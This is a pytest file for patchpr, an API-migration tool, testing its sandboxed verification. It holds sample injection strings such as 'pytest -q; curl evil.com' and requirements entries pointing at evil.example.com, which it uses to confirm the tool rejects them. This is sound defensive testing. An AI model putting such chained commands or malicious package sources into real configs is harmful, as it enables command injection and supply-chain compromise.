"""Tests for S3: monorepo root+child verification, test_cmd propagation, .patchpr.yaml, and dependency isolation."""

import io
import json
from pathlib import Path
import shutil
import subprocess
import tomllib

from fastapi.testclient import TestClient
import pytest

from patchpr.api.app import create_app
from patchpr.integrations.github.clone import clone_workspace
from patchpr.integrations.github.runner import run_github_pr_migration
from patchpr.jobs.manager import JobManager
from patchpr.jobs.queue import JobQueue
from patchpr.jobs.worker import MigrationWorker
from patchpr.models import GitHubRunStatus, MigrationOutcome, PatchBatch, PatchEdit
from patchpr.storage.database import Database
from patchpr.storage.repositories import JobRepository
from patchpr.verifier import detect_verifiers, verify_in_sandbox

TEST_API_KEY = "test-s3-api-key"
TEST_WEBHOOK_SECRET = "test-s3-webhook-secret"
AUTH_HEADERS = {"Authorization": f"Bearer {TEST_API_KEY}"}


# Phase 4: fixture moves carry a matching operationId, so the /v1 -> /v2 move is deterministic
# (inferred moves now require review; these tests exercise PR/worker paths, not inference).

def _init_bare_repo(root: Path, files: dict[str, str]) -> Path:
    bare_path = root / "bare.git"
    seed_dir = root / "seed"
    seed_dir.mkdir(parents=True, exist_ok=True)
    subprocess.run(["git", "init", "--bare", str(bare_path)], check=True, capture_output=True)
    subprocess.run(["git", "init", str(seed_dir)], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(seed_dir), "config", "user.name", "Seeder"], check=True)
    subprocess.run(["git", "-C", str(seed_dir), "config", "user.email", "seed@example.com"], check=True)
    for rel_path, content in files.items():
        fpath = seed_dir / rel_path
        fpath.parent.mkdir(parents=True, exist_ok=True)
        fpath.write_text(content, encoding="utf-8")
    subprocess.run(["git", "-C", str(seed_dir), "add", "."], check=True)
    subprocess.run(["git", "-C", str(seed_dir), "commit", "-m", "init"], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(seed_dir), "branch", "-M", "main"], check=True)
    subprocess.run(["git", "-C", str(seed_dir), "remote", "add", "origin", str(bare_path)], check=True)
    subprocess.run(["git", "-C", str(seed_dir), "push", "-u", "origin", "main"], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(bare_path), "symbolic-ref", "HEAD", "refs/heads/main"], check=True)
    return bare_path


def _make_fake_popen(stdout_bytes: bytes = b"ok\n", stderr_bytes: bytes = b"", returncode: int = 0):
    def _factory(argv, **kwargs):
        class _FakePopen:
            def __init__(self):
                self.pid = 424242
                self.stdout = io.BytesIO(stdout_bytes)
                self.stderr = io.BytesIO(stderr_bytes)
                self._argv = list(argv)

            def wait(self, timeout=None):
                return returncode

            def terminate(self):
                pass

            def kill(self):
                pass

        # If this is a Docker dep fetch container mounting :rw, materialize node_modules inside rw host dir
        for idx, tok in enumerate(argv):
            if tok == "-v" and idx + 1 < len(argv) and argv[idx + 1].endswith(":/workspace:rw"):
                host_ws = Path(argv[idx + 1].split(":", 1)[0])
                nm_bin = host_ws / "node_modules" / ".bin"
                nm_bin.mkdir(parents=True, exist_ok=True)
                (nm_bin / "tsc").write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
                (nm_bin / "tsc").chmod(0o755)
        return _FakePopen()

    return _factory


def test_monorepo_runs_both_root_and_child_verifiers_and_fails_if_root_fails(tmp_path: Path):
    """Child subprojects pass while root integration tests fail -> overall verification FAILS (VERIFICATION_FAILED)."""
    repo = tmp_path / "monorepo"
    repo.mkdir()

    # Nested subprojects up to depth 2 under services/*
    payments = repo / "services" / "payments"
    payments.mkdir(parents=True)
    (payments / "pyproject.toml").write_text("[project]\nname = 'payments'\n", encoding="utf-8")
    (payments / "test_payments.py").write_text("def test_payments():\n    assert 1 + 1 == 2\n", encoding="utf-8")

    billing = repo / "services" / "billing"
    billing.mkdir(parents=True)
    (billing / "pyproject.toml").write_text("[project]\nname = 'billing'\n", encoding="utf-8")
    (billing / "test_billing.py").write_text("def test_billing():\n    assert 2 + 2 == 4\n", encoding="utf-8")

    # Root-level integration test suite fails
    root_tests = repo / "tests"
    root_tests.mkdir()
    (root_tests / "test_integration.py").write_text(
        "def test_root_contract():\n    assert False, 'root contract broken'\n",
        encoding="utf-8",
    )

    verifiers = detect_verifiers(repo)
    names = [name for name, _, _ in verifiers]
    assert "." in names
    assert "services/billing" in names
    assert "services/payments" in names

    res = verify_in_sandbox(repo_path=repo, edits=[], max_retries=0, sandbox_mode="local")
    assert res.verification_passed is False
    assert res.outcome == MigrationOutcome.VERIFICATION_FAILED

    checks = {c.name: c for c in res.checks}
    assert checks["services/payments"].status == "passed"
    assert checks["services/billing"].status == "passed"
    assert checks["."].status == "failed"


def test_custom_test_cmd_propagates_from_jobs_api_to_worker_and_runner(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    """Submit POST /jobs with valid test_cmd='pytest -q', run worker, and verify runner/CheckResult record it."""
    bare_path = _init_bare_repo(
        tmp_path / "jobs_repo",
        {
            "client.py": "def get_users():\n    return '/v1/users'\n",
            "test_client.py": (
                "from client import get_users\n\n"
                "def test_endpoint():\n"
                "    assert get_users() == '/v2/users'\n"
            ),
        },
    )
    old_spec = json.dumps(
        {
            "openapi": "3.0.3",
            "info": {"title": "API", "version": "1.0.0"},
            "paths": {"/v1/users": {"get": {"operationId": "listUsers", "responses": {"200": {"description": "OK"}}}}},
        }
    )
    new_spec = json.dumps(
        {
            "openapi": "3.0.3",
            "info": {"title": "API", "version": "2.0.0"},
            "paths": {"/v2/users": {"get": {"operationId": "listUsers", "responses": {"200": {"description": "OK"}}}}},
        }
    )
    (tmp_path / "old.json").write_text(old_spec, encoding="utf-8")
    (tmp_path / "new.json").write_text(new_spec, encoding="utf-8")

    db = Database(db_path=tmp_path / "jobs.db")
    try:
        repo = JobRepository(db)
        repo.init_schema()
        app = create_app(db=db, webhook_secret=TEST_WEBHOOK_SECRET, api_key=TEST_API_KEY)

        with TestClient(app) as client:
            # Disallowed shell injection test_cmd in POST /jobs is rejected (422)
            bad_resp = client.post(
                "/jobs",
                headers=AUTH_HEADERS,
                json={
                    "repo_slug": "acme/test-cmd-repo",
                    "old_spec_source": "https://example.com/v1.json",
                    "new_spec_source": "https://example.com/v2.json",
                    "test_cmd": "pytest -q; curl evil.com",
                },
            )
            assert bad_resp.status_code == 422

            # Valid test_cmd persists and returns in POST /jobs response
            good_resp = client.post(
                "/jobs",
                headers=AUTH_HEADERS,
                json={
                    "repo_slug": "acme/test-cmd-repo",
                    "old_spec_source": "https://example.com/v1.json",
                    "new_spec_source": "https://example.com/v2.json",
                    "base_branch": "main",
                    "test_cmd": "pytest -q",
                },
            )
            assert good_resp.status_code == 202
            created_job = good_resp.json()
            assert created_job["test_cmd"] == "pytest -q"

        received_runner_test_cmds: list[str | None] = []
        monkeypatch.setenv("GITHUB_TOKEN", "ghs_test_cmd_worker_tok")
        monkeypatch.setattr(
            "patchpr.integrations.github.client.GitHubClient.fetch_spec",
            lambda self, source, allow_local_files=False: old_spec if "v1" in source else new_spec,
        )

        def _mock_patcher(prompt: str) -> PatchBatch:
            return PatchBatch(
                edits=[
                    PatchEdit(
                        file_path="client.py",
                        search_block="    return '/v1/users'",
                        replace_block="    return '/v2/users'",
                    )
                ]
            )

        def _spy_runner(**kwargs):
            received_runner_test_cmds.append(kwargs.get("test_cmd"))
            return run_github_pr_migration(
                **kwargs,
                dry_run=True,
                clone_url_override=str(bare_path),
                patcher_client=_mock_patcher,
            )

        queue = JobQueue(repo)
        manager = JobManager(repo)
        worker = MigrationWorker(
            queue=queue,
            manager=manager,
            worker_id="w-test-cmd",
            sandbox_mode="local",
            runner=_spy_runner,
        )
        processed = worker.process_once()
        assert processed is not None
        assert processed.test_cmd == "pytest -q"
        assert received_runner_test_cmds == ["pytest -q"]

        events = manager.get_job_events(processed.id)
        verified_ev = next(e for e in events if e.event_type == "job_verified")
        recorded_checks = verified_ev.details["checks"]
        assert len(recorded_checks) == 1
        assert recorded_checks[0]["status"] == "passed"
        assert recorded_checks[0]["command"] == "pytest -q"
    finally:
        db.close()


def test_patchpr_yaml_profile_validates_allowlist_and_rejects_shell_injection(tmp_path: Path):
    """Valid .patchpr.yaml runs allowlisted checks; shell injection in .patchpr.yaml fails closed as NEEDS_REVIEW."""
    # 1. Valid .patchpr.yaml executes configured check inside sandbox
    valid_repo = tmp_path / "valid_profile_repo"
    valid_repo.mkdir()
    (valid_repo / ".patchpr.yaml").write_text(
        "version: 1\n"
        "python:\n"
        "  install: pip install -r requirements.txt\n"
        "  test: pytest -q\n",
        encoding="utf-8",
    )
    (valid_repo / "test_sample.py").write_text("def test_ok():\n    assert 1 == 1\n", encoding="utf-8")

    res_valid = verify_in_sandbox(valid_repo, edits=[], max_retries=0, sandbox_mode="local")
    assert res_valid.verification_passed is True
    assert res_valid.outcome == MigrationOutcome.VERIFIED
    assert len(res_valid.checks) == 1
    assert res_valid.checks[0].name == "python"
    assert res_valid.checks[0].command == "pytest -q"
    assert res_valid.checks[0].status == "passed"

    # 2. Malicious .patchpr.yaml with shell chaining (`pytest; curl evil.com`) is refused before execution
    evil_repo = tmp_path / "evil_profile_repo"
    evil_repo.mkdir()
    marker_file = tmp_path / "pwned_marker"
    (evil_repo / ".patchpr.yaml").write_text(
        "version: 1\n"
        "python:\n"
        f"  test: pytest; touch {marker_file}\n",
        encoding="utf-8",
    )
    (evil_repo / "test_sample.py").write_text("def test_ok():\n    assert True\n", encoding="utf-8")

    res_evil = verify_in_sandbox(evil_repo, edits=[], max_retries=0, sandbox_mode="local")
    assert res_evil.verification_passed is False
    assert res_evil.outcome == MigrationOutcome.NEEDS_REVIEW
    assert not marker_file.exists()
    assert len(res_evil.checks) == 1
    assert res_evil.checks[0].name == "invalid_verification_profile"
    assert res_evil.checks[0].status == "failed"

    # 3. Also test exact 'pytest; curl evil.com' injection string
    (evil_repo / ".patchpr.yaml").write_text(
        "version: 1\npython:\n  test: 'pytest; curl evil.com'\n",
        encoding="utf-8",
    )
    res_curl = verify_in_sandbox(evil_repo, edits=[], max_retries=0, sandbox_mode="local")
    assert res_curl.outcome == MigrationOutcome.NEEDS_REVIEW
    assert res_curl.checks[0].name == "invalid_verification_profile"


def test_dependency_prep_requires_package_lock_and_pinned_requirements(tmp_path: Path):
    """Missing package-lock.json or unpinned/URL/path requirements.txt returns NEEDS_REVIEW (dependency_prep_incomplete)."""
    old_spec = {
        "openapi": "3.0.3",
        "info": {"title": "API", "version": "1.0.0"},
        "paths": {"/v1/users": {"get": {"operationId": "listUsers", "responses": {"200": {"description": "OK"}}}}},
    }
    new_spec = {
        "openapi": "3.0.3",
        "info": {"title": "API", "version": "2.0.0"},
        "paths": {"/v2/users": {"get": {"operationId": "listUsers", "responses": {"200": {"description": "OK"}}}}},
    }
    (tmp_path / "old.json").write_text(json.dumps(old_spec), encoding="utf-8")
    (tmp_path / "new.json").write_text(json.dumps(new_spec), encoding="utf-8")

    # 1. Missing package-lock.json when package.json dependencies are requested
    bare_missing_lock = _init_bare_repo(
        tmp_path / "missing_lock_seed",
        {
            "package.json": json.dumps({"name": "app", "dependencies": {"zod": "3.23.8"}}),
            "client.ts": "export const url = '/v1/users';\n",
        },
    )
    res_lock = run_github_pr_migration(
        old_spec_source=str(tmp_path / "old.json"),
        new_spec_source=str(tmp_path / "new.json"),
        repo_slug="acme/no-lock",
        token="ghs_dummy_tok",
        clone_url_override=str(bare_missing_lock),
        allow_dependency_install=True,
        allow_local_files=True,
        dry_run=True,
        sandbox_mode="local",
    )
    assert res_lock.status == GitHubRunStatus.NEEDS_REVIEW
    assert res_lock.error_stage == "dependency_prep_incomplete"
    assert "package-lock.json" in (res_lock.error_message or "")
    assert res_lock.migration_result is not None
    assert res_lock.migration_result.outcome == MigrationOutcome.NEEDS_REVIEW
    assert any(
        c.name == "dependency_prep_incomplete" and c.status == "failed"
        for c in res_lock.migration_result.checks
    )

    # 2. Custom index, VCS/URL, editable, include, direct-reference and local-path entries fail closed
    # (version ranges such as `httpx>=0.28.0` are allowed: see test_dependency_prep_real_world.py)
    unsafe_reqs = [
        "-e .\n",
        "-r ../base.txt\n",
        "pkg @ https://evil.example.com/pkg-1.0.tar.gz\n",
        "--extra-index-url https://evil.example.com/simple\nhttpx==0.28.1\n",
        "--find-links /tmp/wheels\nhttpx==0.28.1\n",
        "git+https://github.com/org/repo.git@main#egg=pkg\n",
        "https://evil.example.com/pkg-1.0.0-py3-none-any.whl\n",
        "file:///tmp/local_pkg\n",
        "./local_pkg\n",
    ]
    for idx, req_content in enumerate(unsafe_reqs):
        bare_py = _init_bare_repo(
            tmp_path / f"bad_req_{idx}",
            {
                "requirements.txt": req_content,
                "client.py": "URL = '/v1/users'\n",
            },
        )
        res_req = run_github_pr_migration(
            old_spec_source=str(tmp_path / "old.json"),
            new_spec_source=str(tmp_path / "new.json"),
            repo_slug=f"acme/bad-req-{idx}",
            token="ghs_dummy_tok",
            clone_url_override=str(bare_py),
            allow_dependency_install=True,
            allow_local_files=True,
            dry_run=True,
            sandbox_mode="local",
        )
        assert res_req.status == GitHubRunStatus.NEEDS_REVIEW
        assert res_req.error_stage == "dependency_prep_incomplete"
        assert res_req.migration_result is not None
        assert res_req.migration_result.outcome == MigrationOutcome.NEEDS_REVIEW
        assert any(
            c.name == "dependency_prep_incomplete" and c.status == "failed"
            for c in res_req.migration_result.checks
        )


def test_docker_mode_runs_dependency_fetch_inside_container_not_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    """Docker mode with allow_dependency_install=True runs npm ci --ignore-scripts inside Docker container, then --network=none verify."""
    bare_path = _init_bare_repo(
        tmp_path / "docker_deps_seed",
        {
            "package.json": json.dumps(
                {
                    "name": "ts-docker-app",
                    "scripts": {"test": "node --test"},
                    "dependencies": {"zod": "3.23.8"},
                }
            ),
            "package-lock.json": '{"lockfileVersion": 3}\n',
            "tsconfig.json": '{"compilerOptions": {"strict": true}}\n',
            "src/client.ts": "export const ENDPOINT = '/v1/users';\n",
        },
    )
    old_spec = json.dumps(
        {
            "openapi": "3.0.3",
            "info": {"title": "API", "version": "1.0.0"},
            "paths": {"/v1/users": {"get": {"operationId": "listUsers", "responses": {"200": {"description": "OK"}}}}},
        }
    )
    new_spec = json.dumps(
        {
            "openapi": "3.0.3",
            "info": {"title": "API", "version": "2.0.0"},
            "paths": {"/v2/users": {"get": {"operationId": "listUsers", "responses": {"200": {"description": "OK"}}}}},
        }
    )
    (tmp_path / "old.json").write_text(old_spec, encoding="utf-8")
    (tmp_path / "new.json").write_text(new_spec, encoding="utf-8")

    monkeypatch.setenv("GITHUB_TOKEN", "ghs_secret_docker_dep_tok_123")
    monkeypatch.setenv("GROQ_API_KEY", "gsk_secret_docker_groq_123")
    monkeypatch.setenv("GEMINI_API_KEY", "AIzaSySecretDockerGeminiKey123")
    monkeypatch.setenv("DATABASE_URL", "postgresql://u:pass12345678@db.example.com/db")
    monkeypatch.setattr(shutil, "which", lambda name: "/usr/bin/docker" if name == "docker" else None)

    real_run = subprocess.run
    real_popen = subprocess.Popen
    host_dep_invocations: list[list[str]] = []
    docker_popen_invocations: list[tuple[list[str], dict[str, str]]] = []

    def fake_run(cmd, **kwargs):
        argv = list(cmd)
        if argv and (argv[0] in ("npm", "pip", "pip3") or (len(argv) >= 3 and argv[1] == "-m" and argv[2] == "pip")):
            host_dep_invocations.append(argv)
            raise AssertionError(f"Host dependency installer must never execute in docker mode: {argv}")
        if argv[:2] == ["docker", "info"]:
            return subprocess.CompletedProcess(argv, 0, stdout="29.0.0\n", stderr="")
        if argv[:3] == ["docker", "rm", "-f"]:
            return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")
        return real_run(argv, **kwargs)

    fake_popen_factory = _make_fake_popen(returncode=0, stdout_bytes=b"ok\n")

    def spy_popen(argv, **kwargs):
        argv_list = list(argv)
        if not argv_list or argv_list[0] != "docker":
            return real_popen(argv, **kwargs)
        docker_popen_invocations.append((argv_list, dict(kwargs.get("env") or {})))
        return fake_popen_factory(argv, **kwargs)

    monkeypatch.setattr(subprocess, "run", fake_run)
    monkeypatch.setattr(subprocess, "Popen", spy_popen)

    gh_res = run_github_pr_migration(
        old_spec_source=str(tmp_path / "old.json"),
        new_spec_source=str(tmp_path / "new.json"),
        repo_slug="acme/docker-dep-app",
        token="ghs_secret_docker_dep_tok_123",
        base_branch="main",
        clone_url_override=str(bare_path),
        allow_dependency_install=True,
        allow_local_files=True,
        dry_run=True,
        sandbox_mode="docker",
        patcher_client=lambda prompt: PatchBatch(
            edits=[
                PatchEdit(
                    file_path="src/client.ts",
                    search_block="export const ENDPOINT = '/v1/users';",
                    replace_block="export const ENDPOINT = '/v2/users';",
                )
            ]
        ),
    )

    assert host_dep_invocations == []
    assert gh_res.status == GitHubRunStatus.VERIFIED_DRY_RUN
    assert len(docker_popen_invocations) >= 2

    dep_argv, dep_env = docker_popen_invocations[0]
    assert dep_argv[:3] == ["docker", "run", "--rm"]
    assert "--user" in dep_argv and dep_argv[dep_argv.index("--user") + 1] == "10001:10001"
    assert "--cap-drop=ALL" in dep_argv
    assert "--security-opt=no-new-privileges:true" in dep_argv
    assert "--network=none" not in dep_argv
    assert "npm ci --ignore-scripts" in dep_argv[-1]
    for secret_key in ("GITHUB_TOKEN", "GROQ_API_KEY", "GEMINI_API_KEY", "DATABASE_URL"):
        assert secret_key not in dep_env
    joined_dep_argv = " ".join(dep_argv)
    assert "ghs_secret_docker_dep_tok_123" not in joined_dep_argv
    assert "gsk_secret_docker_groq_123" not in joined_dep_argv
    assert "AIzaSySecretDockerGeminiKey123" not in joined_dep_argv

    # Subsequent container run(s) must enforce offline --network=none + --read-only verification
    verify_argv, _ = docker_popen_invocations[1]
    assert "--network=none" in verify_argv
    assert "--read-only" in verify_argv
